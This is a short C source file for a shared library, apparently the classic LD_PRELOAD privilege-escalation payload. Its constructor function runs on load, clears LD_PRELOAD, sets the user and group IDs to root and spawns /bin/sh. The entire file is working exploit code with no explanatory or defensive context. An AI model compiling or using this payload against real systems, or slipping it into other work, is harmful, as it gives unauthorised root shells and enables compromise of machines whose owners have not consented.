#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void init(void) {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    execl("/bin/sh", "sh", NULL);
}
